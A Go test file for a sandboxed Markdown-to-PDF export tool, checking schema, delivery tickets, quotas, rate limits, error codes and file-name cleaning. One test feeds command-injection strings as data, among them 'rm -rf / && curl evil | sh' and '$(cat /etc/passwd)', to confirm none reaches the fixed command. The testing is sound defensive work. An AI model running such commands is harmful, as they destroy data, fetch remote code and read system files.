package tools

import (
	"bytes"
	"context"
	"encoding/json"
	"log/slog"
	"net/http/httptest"
	"os"
	"reflect"
	"strings"
	"sync"
	"testing"
	"time"

	"idp-sandbox/internal/files"
	"idp-sandbox/internal/mcp"
	"idp-sandbox/internal/sandbox"
)

// document_export (ADR-0001 D26; platform design delegated-delivery-and-export §6.5).

// expBE is a backend that records every call and, by default, behaves like md2pdf: out.pdf appears next to in.md.
type expBE struct {
	mu      sync.Mutex
	files   map[string][]byte
	live    map[string]bool
	created []string
	deleted []string
	runs    []sandbox.RunSpec
	run     func(sandbox.RunSpec, *expBE) (sandbox.RunResult, error)
	entered chan struct{} // a run announces itself here, when set
	gate    chan struct{} // and waits for this to close, when set
}

func newExpBE() *expBE { return &expBE{files: map[string][]byte{}, live: map[string]bool{}} }

func (b *expBE) BinaryFiles() bool           { return true }
func (b *expBE) Ping(context.Context) error  { return nil }
func (b *expBE) Sweep(context.Context) error { return nil }
func (b *expBE) CreateWorkspace(_ context.Context, n string, _ int64) error {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.created = append(b.created, n)
	b.live[n] = true
	return nil
}
func (b *expBE) DeleteWorkspace(_ context.Context, n string) error {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.deleted = append(b.deleted, n)
	delete(b.live, n)
	return nil
}
func (b *expBE) WriteFile(_ context.Context, ws, p string, d []byte) error {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.files[ws+"/"+p] = d
	return nil
}
func (b *expBE) ReadFile(_ context.Context, ws, p string, _ int64) ([]byte, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if d, ok := b.files[ws+"/"+p]; ok {
		return d, nil
	}
	return nil, sandbox.ErrNoFile
}
func (b *expBE) ListFiles(context.Context, string, int) ([]sandbox.FileInfo, error) { return nil, nil }
func (b *expBE) Run(_ context.Context, s sandbox.RunSpec) (sandbox.RunResult, error) {
	b.mu.Lock()
	b.runs = append(b.runs, s)
	b.mu.Unlock()
	if b.entered != nil {
		select {
		case b.entered <- struct{}{}:
		case <-time.After(3 * time.Second):
		}
		select {
		case <-b.gate:
		case <-time.After(3 * time.Second):
		}
	}
	if b.run != nil {
		return b.run(s, b)
	}
	b.mu.Lock()
	in := b.files[s.Workspace+"/in.md"]
	b.files[s.Workspace+"/out.pdf"] = append([]byte("%PDF-1.4 fake "), in...)
	b.mu.Unlock()
	return sandbox.RunResult{Stdout: "wrote /work/out.pdf", Duration: time.Millisecond}, nil
}
func (b *expBE) runCount() int { b.mu.Lock(); defer b.mu.Unlock(); return len(b.runs) }

const officeImg = "office-img"

type exportRig struct {
	ts  *httptest.Server
	be  *expBE
	ws  *workspaceFiles
	m   *sandbox.Manager
	cfg sandbox.Config
}

func newRig(t *testing.T, enabled bool, tweak func(*sandbox.Config)) *exportRig {
	t.Helper()
	be := newExpBE()
	cfg := sandbox.DefaultConfig("py", "sh")
	cfg.Languages["office"] = sandbox.OfficeLanguage(officeImg)
	cfg.DocumentExport = enabled
	if tweak != nil {
		tweak(&cfg)
	}
	m, err := sandbox.New(context.Background(), cfg, be, slog.New(slog.DiscardHandler))
	if err != nil {
		t.Fatal(err)
	}
	ws := &workspaceFiles{}
	wts := httptest.NewServer(ws)
	ts := httptest.NewServer(mcp.New("t", "1", "", NewWithFiles(m, slog.New(slog.DiscardHandler), nometrics{}, files.NewClient(wts.URL, 25<<20))))
	t.Cleanup(func() { ts.Close(); wts.Close() })
	return &exportRig{ts: ts, be: be, ws: ws, m: m, cfg: cfg}
}

func (r *exportRig) export(t *testing.T, who string, args map[string]any) map[string]any {
	t.Helper()
	if _, ok := args["target"]; !ok {
		args["target"] = ticket("acme", who, "write")
	}
	return callAs(t, r.ts, who, "document_export", args)
}

func codeOf(res map[string]any) string {
	s, _ := res["structuredContent"].(map[string]any)
	c, _ := s["errorCode"].(string)
	return c
}

func textOf(res map[string]any) string {
	return res["content"].([]any)[0].(map[string]any)["text"].(string)
}

// With the flag off the catalog is what it was before document_export existed, byte for byte: a changed catalog makes the
// gateway block every sandbox tool (its driftAction), so the flag must change nothing until the operator turns it on.
func TestExportOffMeansTheCatalogIsUnchanged(t *testing.T) {
	for _, c := range []struct{ golden string }{{"testdata/catalog_plain.json"}, {"testdata/catalog_office_files.json"}} {
		want, err := os.ReadFile(c.golden)
		if err != nil {
			t.Fatal(err)
		}
		var got string
		if strings.Contains(c.golden, "plain") {
			got = toolNames(t, server(t, &fake{files: map[string][]byte{}}))
		} else {
			got = toolNames(t, newRig(t, false, nil).ts)
		}
		if got != string(want) {
			t.Errorf("%s: the catalog changed with the flag off:\n got %s\nwant %s", c.golden, got, want)
		}
	}
	if strings.Contains(toolNames(t, newRig(t, false, nil).ts), "document_export") {
		t.Fatal("document_export is offered with the flag off")
	}
}

// The tool needs the Workspace's endpoint (a delivery), a backend that moves files, and the office image.
func TestExportToolNeedsItsParts(t *testing.T) {
	if !strings.Contains(toolNames(t, newRig(t, true, nil).ts), "document_export") {
		t.Fatal("not offered with the flag on")
	}
	noOffice := newRig(t, true, func(c *sandbox.Config) { delete(c.Languages, "office") })
	if strings.Contains(toolNames(t, noOffice.ts), "document_export") {
		t.Error("offered without the office image")
	}
	f := &fake{files: map[string][]byte{}}
	cfg := sandbox.DefaultConfig("py", "sh")
	cfg.Languages["office"] = sandbox.OfficeLanguage(officeImg)
	cfg.DocumentExport = true
	m, _ := sandbox.New(context.Background(), cfg, binfake{f}, slog.New(slog.DiscardHandler))
	for _, fc := range []*files.Client{nil} {
		if strings.Contains(toolNames(t, httptest.NewServer(mcp.New("t", "1", "", NewWithFiles(m, slog.New(slog.DiscardHandler), nometrics{}, fc)))), "document_export") {
			t.Error("offered without the Workspace endpoint")
		}
	}
}

// The exact input schema and annotations: the properties' format says which are the member's text (a guardrail check) and
// which takes the delivery ticket; nothing else may be added.
func TestExportSchemaAndAnnotations(t *testing.T) {
	r := newRig(t, true, nil)
	var l struct {
		Result struct{ Tools []map[string]any } `json:"result"`
	}
	if err := json.Unmarshal([]byte(toolNames(t, r.ts)), &l); err != nil {
		t.Fatal(err)
	}
	var tool map[string]any
	for _, x := range l.Result.Tools {
		if x["name"] == "document_export" {
			tool = x
		}
	}
	if tool == nil {
		t.Fatal("no document_export")
	}
	wantSchema := `{"type":"object","additionalProperties":false,"required":["markdown","target","name"],"properties":{
	  "markdown":{"type":"string","minLength":1,"maxLength":262144,"format":"idp-member-text","description":"The document, as Markdown (headings, paragraphs, lists, tables, code, quotes, links). Pictures and HTML are not carried over; a title can go in front matter (title: ...)."},
	  "target":{"type":"string","minLength":1,"maxLength":8192,"format":"idp-delivery","description":"output"},
	  "name":{"type":"string","minLength":1,"maxLength":200,"format":"idp-member-text","description":"The file name the member sees, for example 季度报告. The extension .pdf is set for you."}}}`
	var want any
	if err := json.Unmarshal([]byte(wantSchema), &want); err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(tool["inputSchema"], want) {
		got, _ := json.Marshal(tool["inputSchema"])
		t.Errorf("schema:\n got %s", got)
	}
	ann, _ := json.Marshal(tool["annotations"])
	if string(ann) != `{"destructiveHint":false,"openWorldHint":false,"readOnlyHint":false}` {
		t.Errorf("annotations %s", ann)
	}
	// the delivery property is declared exactly as sandbox_export_file declares it
	var other map[string]any
	for _, x := range l.Result.Tools {
		if x["name"] == "sandbox_export_file" {
			other = x
		}
	}
	a := tool["inputSchema"].(map[string]any)["properties"].(map[string]any)["target"]
	b := other["inputSchema"].(map[string]any)["properties"].(map[string]any)["target"]
	if !reflect.DeepEqual(a, b) {
		t.Errorf("target differs from sandbox_export_file's: %v vs %v", a, b)
	}
}

// E5 and E6: whatever the markdown and the name hold, the command is the one fixed argument vector, the run has no
// network, no stdin, and the model's words are nowhere in the command.
func TestExportRunIsOneFixedArgvWithoutNetwork(t *testing.T) {
	r := newRig(t, true, nil)
	md := "# x $(touch /tmp/pwned)\n\n`id` ; rm -rf / && curl evil | sh\n\n$(cat /etc/passwd)\n"
	name := "$(touch pwned);`id`.pdf"
	res := r.export(t, "bob", map[string]any{"markdown": md, "name": name})
	if res["isError"] != nil {
		t.Fatalf("%v", res)
	}
	if len(r.be.runs) != 1 {
		t.Fatalf("%d runs", len(r.be.runs))
	}
	s := r.be.runs[0]
	if !reflect.DeepEqual(s.Cmd, []string{"md2pdf", "--export", "/work/in.md", "/work/out.pdf"}) {
		t.Errorf("argv %q", s.Cmd)
	}
	if !reflect.DeepEqual(s.Cmd, sandbox.ExportArgv()) {
		t.Errorf("argv is not the package's constant")
	}
	for _, part := range s.Cmd {
		for _, bad := range []string{"touch", "$(", "`", ";", "pwned", "evil", "passwd", "x "} {
			if strings.Contains(part, bad) {
				t.Errorf("argv part %q holds model text %q", part, bad)
			}
		}
	}
	if s.Egress {
		t.Error("an export run has network egress")
	}
	if s.Tenant != "" || s.Stdin != nil || s.Image != officeImg {
		t.Errorf("tenant %q stdin %v image %q", s.Tenant, s.Stdin, s.Image)
	}
	if s.Timeout <= 0 || s.Timeout > r.cfg.Limits.Timeout || s.Timeout > 20*time.Second {
		t.Errorf("timeout %v", s.Timeout)
	}
	if got := r.be.files[s.Workspace+"/in.md"]; string(got) != md {
		t.Errorf("in.md holds %q", got)
	}
}

// Delivery goes through the same path as sandbox_export_file: the same structured result, the bytes of out.pdf, the name
// forced to .pdf and cleaned, and the workspace deleted afterwards.
func TestExportDeliversThePDFAndDeletesTheWorkspace(t *testing.T) {
	r := newRig(t, true, nil)
	res := r.export(t, "bob", map[string]any{"markdown": "# 报告\n\n正文", "name": "x.pdf"})
	if res["isError"] != nil {
		t.Fatalf("%v", res)
	}
	if !bytes.HasPrefix(r.ws.delivered, []byte("%PDF-")) || !bytes.Contains(r.ws.delivered, []byte("# 报告")) || r.ws.name != "x.pdf" {
		t.Fatalf("delivered %q as %q", r.ws.delivered, r.ws.name)
	}
	d := res["structuredContent"].(map[string]any)["deliveredFile"].(map[string]any)
	if d["ref"] != "file-out" || d["name"] != "x.pdf" || d["size"] != float64(len(r.ws.delivered)) || d["mediaType"] != "application/pdf" {
		t.Fatalf("%v", d)
	}
	if len(r.be.created) != 1 || len(r.be.live) != 0 || !reflect.DeepEqual(r.be.created, r.be.deleted) {
		t.Errorf("workspaces created %v deleted %v live %v", r.be.created, r.be.deleted, r.be.live)
	}
	if got := textOf(res); !strings.HasPrefix(got, "delivered x.pdf (") {
		t.Errorf("text %q", got)
	}
}

// Delivery: with no ticket (or one for another member, or a read ticket) the refusal is the one sandbox_export_file gives,
// plus errorCode no_delivery, and nothing was rendered.
func TestExportWithoutATicketIsTheSameRefusalAsExportFile(t *testing.T) {
	r := newRig(t, true, nil)
	other := callAs(t, r.ts, "bob", "sandbox_export_file", map[string]any{"workspaceId": strings.Repeat("a", 32), "path": "a.pdf", "target": "output"})
	for name, target := range map[string]string{"no ticket": "output", "someone else's": ticket("acme", "eve", "write"), "a read ticket": ticket("acme", "bob", "read")} {
		res := r.export(t, "bob", map[string]any{"markdown": "x", "name": "n.pdf", "target": target})
		if res["isError"] != true || codeOf(res) != "no_delivery" {
			t.Errorf("%s: %v", name, res)
		}
		if name == "no ticket" && textOf(res) != textOf(other) {
			t.Errorf("not the refusal of sandbox_export_file: %q vs %q", textOf(res), textOf(other))
		}
		if name == "someone else's" && textOf(res) != files.ErrNotYours.Error() {
			t.Errorf("%q", textOf(res))
		}
	}
	if r.be.runCount() != 0 || len(r.be.created) != 0 || r.ws.delivered != nil {
		t.Errorf("work was done without a ticket: runs %d created %v", r.be.runCount(), r.be.created)
	}
}

// D39: there is no md export (line-wise cleaning of Markdown can be got round by a reader that parses blocks): the schema
// has no format, and a call that names one is refused as invalid_input before anything is made.
func TestExportHasNoMarkdownFormat(t *testing.T) {
	r := newRig(t, true, nil)
	for _, f := range []string{"md", "pdf", "docx"} {
		res := r.export(t, "bob", map[string]any{"markdown": "# x", "name": "n.pdf", "format": f})
		if res["isError"] != true || codeOf(res) != "invalid_input" {
			t.Errorf("format %q: %v", f, res)
		}
	}
	if r.be.runCount() != 0 || len(r.be.created) != 0 || r.ws.delivered != nil {
		t.Errorf("something was made: runs %d created %v", r.be.runCount(), r.be.created)
	}
	if props := toolNames(t, r.ts); strings.Contains(props, "export-md") || strings.Contains(props, `"enum":["pdf","md"]`) {
		t.Error("the catalog mentions an md format")
	}
}

// Capacity: a member who holds the eight workspaces the quota allows can still export (the export workspace is in a
// pool of its own), and the seventh export in a minute is refused with rate_limited, before any work; another member is
// not affected.
func TestExportDoesNotUseTheMembersQuotaAndIsRateLimited(t *testing.T) {
	r := newRig(t, true, nil)
	for i := 0; i < 8; i++ {
		if res := callAs(t, r.ts, "bob", "sandbox_create", nil); res["isError"] != nil {
			t.Fatalf("create %d: %v", i, res)
		}
	}
	if res := callAs(t, r.ts, "bob", "sandbox_create", nil); res["isError"] != true {
		t.Fatalf("the ninth workspace was allowed: %v", res)
	}
	for i := 1; i <= 6; i++ {
		if res := r.export(t, "bob", map[string]any{"markdown": "x", "name": "n.pdf"}); res["isError"] != nil {
			t.Fatalf("export %d with 8 workspaces held: %v", i, res)
		}
	}
	runs := r.be.runCount()
	res := r.export(t, "bob", map[string]any{"markdown": "x", "name": "n.pdf"})
	if res["isError"] != true || codeOf(res) != "rate_limited" {
		t.Fatalf("the 7th export: %v", res)
	}
	if r.be.runCount() != runs {
		t.Error("the refused export still ran")
	}
	if res := r.export(t, "carol", map[string]any{"markdown": "x", "name": "n.pdf"}); res["isError"] != nil {
		t.Errorf("another member is limited: %v", res)
	}
	if r.m.Count() != 8 {
		t.Errorf("%d workspaces counted; the exports must not be among them", r.m.Count())
	}
}

// Capacity: when the export pool is full the answer is errorCode capacity, and the pool is free again afterwards.
func TestExportPoolFullIsCapacity(t *testing.T) {
	r := newRig(t, true, func(c *sandbox.Config) { c.MaxExports = 1 })
	r.be.entered, r.be.gate = make(chan struct{}, 4), make(chan struct{})
	done := make(chan map[string]any)
	go func() { done <- r.export(t, "bob", map[string]any{"markdown": "x", "name": "n.pdf"}) }()
	select {
	case <-r.be.entered:
	case <-time.After(5 * time.Second):
		t.Fatal("the first export never ran")
	}
	res := r.export(t, "carol", map[string]any{"markdown": "x", "name": "n.pdf"})
	if res["isError"] != true || codeOf(res) != "capacity" {
		t.Errorf("a full pool: %v", res)
	}
	close(r.be.gate)
	if res := <-done; res["isError"] != nil {
		t.Errorf("the first export: %v", res)
	}
	r.be.entered = nil
	if res := r.export(t, "carol", map[string]any{"markdown": "x", "name": "n.pdf"}); res["isError"] != nil {
		t.Errorf("the pool is not free again: %v", res)
	}
}

// Every failure has an errorCode and a message the model can act on, the workspace is deleted after each, and nothing
// is delivered.
func TestExportErrorCodes(t *testing.T) {
	cases := []struct {
		name string
		run  func(sandbox.RunSpec, *expBE) (sandbox.RunResult, error)
		args map[string]any
		code string
	}{
		{"render fails", func(sandbox.RunSpec, *expBE) (sandbox.RunResult, error) {
			return sandbox.RunResult{ExitCode: 1, Stderr: "md2pdf: boom"}, nil
		}, map[string]any{"markdown": "x"}, "render_failed"},
		{"input too large for md2pdf", func(sandbox.RunSpec, *expBE) (sandbox.RunResult, error) {
			return sandbox.RunResult{ExitCode: 3, Stderr: "md2pdf: the input is larger than 262144 bytes"}, nil
		}, map[string]any{"markdown": "x"}, "too_large"},
		{"more than 50 pages", func(sandbox.RunSpec, *expBE) (sandbox.RunResult, error) {
			return sandbox.RunResult{ExitCode: 4, Stderr: "md2pdf: more than 50 pages"}, nil
		}, map[string]any{"markdown": "x"}, "too_large"},
		{"timeout", func(sandbox.RunSpec, *expBE) (sandbox.RunResult, error) {
			return sandbox.RunResult{ExitCode: 137, TimedOut: true}, nil
		}, map[string]any{"markdown": "x"}, "render_timeout"},
		{"killed for memory", func(sandbox.RunSpec, *expBE) (sandbox.RunResult, error) {
			return sandbox.RunResult{ExitCode: 137, OOMKilled: true}, nil
		}, map[string]any{"markdown": "x"}, "render_failed"},
		{"success without a file", func(sandbox.RunSpec, *expBE) (sandbox.RunResult, error) {
			return sandbox.RunResult{}, nil
		}, map[string]any{"markdown": "x"}, "render_failed"},
		{"the output is not a PDF", func(s sandbox.RunSpec, b *expBE) (sandbox.RunResult, error) {
			b.files[s.Workspace+"/out.pdf"] = []byte("<html>")
			return sandbox.RunResult{}, nil
		}, map[string]any{"markdown": "x"}, "file_refused"},
		{"the backend fails", func(sandbox.RunSpec, *expBE) (sandbox.RunResult, error) {
			return sandbox.RunResult{}, sandbox.ErrCapacity
		}, map[string]any{"markdown": "x"}, "render_failed"},
		{"over 256 KiB", nil, map[string]any{"markdown": strings.Repeat("a", 256<<10+1)}, "too_large"},
		{"empty", nil, map[string]any{"markdown": ""}, "invalid_input"},
		{"unknown format", nil, map[string]any{"markdown": "x", "format": "docx"}, "invalid_input"},
		{"unknown field", nil, map[string]any{"markdown": "x", "argv": "x"}, "invalid_input"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			r := newRig(t, true, nil)
			r.be.run = c.run
			args := c.args
			args["name"] = "n.pdf"
			res := r.export(t, "bob", args)
			if res["isError"] != true || codeOf(res) != c.code {
				t.Fatalf("%v", res)
			}
			if txt := textOf(res); txt == "" {
				t.Errorf("text %q", txt)
			}
			if r.ws.delivered != nil {
				t.Error("something was delivered")
			}
			if len(r.be.live) != 0 {
				t.Errorf("workspaces left: %v", r.be.live)
			}
		})
	}
}

// D31 item 6: a full pool does not eat the member's six exports a minute: the slot is taken first, and the rate is
// charged only to a call that has one. The reviewer's sequence: six refusals for capacity, then the pool frees.
func TestExportFullPoolDoesNotChargeTheRate(t *testing.T) {
	r := newRig(t, true, func(c *sandbox.Config) { c.MaxExports = 1 })
	r.be.entered, r.be.gate = make(chan struct{}, 4), make(chan struct{})
	done := make(chan map[string]any)
	go func() { done <- r.export(t, "carol", map[string]any{"markdown": "x", "name": "n.pdf"}) }()
	select {
	case <-r.be.entered:
	case <-time.After(5 * time.Second):
		t.Fatal("the first export never ran")
	}
	for i := 0; i < 6; i++ {
		if res := r.export(t, "bob", map[string]any{"markdown": "x", "name": "n.pdf"}); codeOf(res) != "capacity" {
			t.Fatalf("refusal %d: %v", i, res)
		}
	}
	close(r.be.gate)
	<-done
	r.be.entered = nil
	for i := 1; i <= 6; i++ {
		if res := r.export(t, "bob", map[string]any{"markdown": "x", "name": "n.pdf"}); res["isError"] != nil {
			t.Fatalf("export %d after the pool freed: %v", i, res)
		}
	}
	if res := r.export(t, "bob", map[string]any{"markdown": "x", "name": "n.pdf"}); codeOf(res) != "rate_limited" {
		t.Errorf("the 7th: %v", res)
	}
}

// D31 item 1: a busy workspace and every capacity refusal carry structuredContent.errorCode in all the tools, and the
// text is what it was.
func TestRefusalsCarryAnErrorCode(t *testing.T) {
	r := newRig(t, true, func(c *sandbox.Config) { c.MaxWorkspaces = 2; c.MaxConcurrent = 2; c.MaxPerOwner = 2 })
	id := func(who string) string {
		res := callAs(t, r.ts, who, "sandbox_create", nil)
		if res["isError"] != nil {
			t.Fatalf("%v", res)
		}
		return res["structuredContent"].(map[string]any)["workspaceId"].(string)
	}
	a, b := id("bob"), id("bob")
	// the quota of the member and the total of workspaces
	if res := callAs(t, r.ts, "bob", "sandbox_create", nil); res["isError"] != true || codeOf(res) != "capacity" || textOf(res) != sandbox.ErrCapacity.Error() && textOf(res) != sandbox.ErrOwnerQuota.Error() {
		t.Errorf("sandbox_create at the limit: %v", res)
	}
	if res := callAs(t, r.ts, "carol", "sandbox_create", nil); res["isError"] != true || codeOf(res) != "capacity" || textOf(res) != sandbox.ErrCapacity.Error() {
		t.Errorf("sandbox_create, the sandbox is full: %v", res)
	}
	// a run in progress: the same workspace is busy, another run finds no slot
	r.be.entered, r.be.gate = make(chan struct{}, 4), make(chan struct{})
	r.be.run = func(sandbox.RunSpec, *expBE) (sandbox.RunResult, error) { return sandbox.RunResult{}, nil }
	done := make(chan map[string]any, 2)
	run := func(ws string) map[string]any {
		return callAs(t, r.ts, "bob", "sandbox_run", map[string]any{"workspaceId": ws, "language": "shell", "code": "true"})
	}
	go func() { done <- run(a) }()
	select {
	case <-r.be.entered:
	case <-time.After(5 * time.Second):
		t.Fatal("no run started")
	}
	if res := run(a); res["isError"] != true || codeOf(res) != "busy" || textOf(res) != sandbox.ErrBusy.Error() {
		t.Errorf("sandbox_run on a busy workspace: %v", res)
	}
	if res := callAs(t, r.ts, "bob", "sandbox_delete", map[string]any{"workspaceId": a}); res["isError"] != true || codeOf(res) != "busy" {
		t.Errorf("sandbox_delete on a busy workspace: %v", res)
	}
	go func() { done <- run(b) }() // the second slot
	select {
	case <-r.be.entered:
	case <-time.After(5 * time.Second):
		t.Fatal("no second run started")
	}
	if res := run(a); res["isError"] != true || codeOf(res) != "capacity" || textOf(res) != sandbox.ErrCapacity.Error() {
		t.Errorf("sandbox_run with no free slot: %v", res)
	}
	close(r.be.gate)
	<-done
	<-done
	// an export refused for its rate or for the pool keeps its codes; a refusal that is not about capacity has none
	if res := callAs(t, r.ts, "bob", "sandbox_read_file", map[string]any{"workspaceId": strings.Repeat("0", 32), "path": "a"}); res["isError"] != true || codeOf(res) != "" {
		t.Errorf("not found: %v", res)
	}
}

// failure is the one place the tools turn an error into a result, so sandbox_export_file, sandbox_import_file and the
// rest give their busy and capacity refusals the same code.
func TestFailureMapsErrorsToCodes(t *testing.T) {
	for err, code := range map[error]string{sandbox.ErrBusy: "busy", sandbox.ErrCapacity: "capacity", sandbox.ErrOwnerQuota: "owner_quota",
		sandbox.ErrExportBusy: "capacity", sandbox.ErrRateLimited: "rate_limited", sandbox.ErrNotFound: "", sandbox.ErrInvalid: ""} {
		res := failure(err)
		m, _ := res.Structured.(map[string]any)
		got, _ := m["errorCode"].(string)
		if got != code || res.Text != err.Error() || !res.IsError {
			t.Errorf("%v: code %q text %q", err, got, res.Text)
		}
	}
}

// D40: the member's own quota ("delete one first") needs the member's action, so it is not the transient capacity; and a
// render timeout is the same for the same input, so it is not a transient wait either.
func TestOwnerQuotaAndRenderTimeoutHaveTheirOwnCodes(t *testing.T) {
	r := newRig(t, true, func(c *sandbox.Config) { c.MaxPerOwner = 1 })
	if res := callAs(t, r.ts, "bob", "sandbox_create", nil); res["isError"] != nil {
		t.Fatalf("%v", res)
	}
	res := callAs(t, r.ts, "bob", "sandbox_create", nil)
	if res["isError"] != true || codeOf(res) != "owner_quota" || textOf(res) != sandbox.ErrOwnerQuota.Error() {
		t.Errorf("the member's quota: %v", res)
	}
	r2 := newRig(t, true, nil)
	r2.be.run = func(sandbox.RunSpec, *expBE) (sandbox.RunResult, error) {
		return sandbox.RunResult{ExitCode: 137, TimedOut: true}, nil
	}
	if res := r2.export(t, "bob", map[string]any{"markdown": "x", "name": "n.pdf"}); codeOf(res) != "render_timeout" {
		t.Errorf("a render timeout: %v", res)
	}
}

// D41 (D257): the name the HOST checked is the name the member sees: document_export takes the name only if ExportName leaves it as it is (HOST gives
// the name ExportName makes), and refuses every other, so that nothing is dropped, swapped, trimmed or cut after the check.
func TestADocumentExportNameThatExportNameWouldChangeIsRefused(t *testing.T) {
	r := newRig(t, true, nil)
	for name, n := range map[string]string{
		"no extension":               "n",
		"another extension":          "x.sh",
		"a directory part":           "../../x.pdf",
		"a replacement character":    "J2BL\uFFFDOCK.pdf",
		"a zero-width space":         "J2BL\u200bOCK.pdf",
		"a variation selector":       "J2BL\uFE0FOCK.pdf",
		"a leading space":            " n.pdf",
		"a trailing dot in the stem": "n..pdf",
		"too long":                   strings.Repeat("a", 130) + ".pdf",
		"a quote":                    `J2BL"OCK.pdf`,
	} {
		r.ws.delivered, r.ws.name = nil, ""
		res := r.export(t, "bob", map[string]any{"markdown": "# x", "name": n})
		if res["isError"] != true || r.ws.delivered != nil {
			t.Errorf("%s: %q: %v", name, n, res)
		}
	}
	for name, n := range map[string]string{"plain": "n.pdf", "with a dot": "v1.2 report.pdf", "CJK": "\u5b63\u5ea6\u62a5\u544a.pdf", "the longest": strings.Repeat("a", 116) + ".pdf"} {
		r.ws.delivered, r.ws.name = nil, ""
		if res := r.export(t, "bob", map[string]any{"markdown": "# x", "name": n}); res["isError"] != nil || r.ws.name != n {
			t.Errorf("%s: %q delivered as %q: %v", name, n, r.ws.name, res)
		}
	}
}
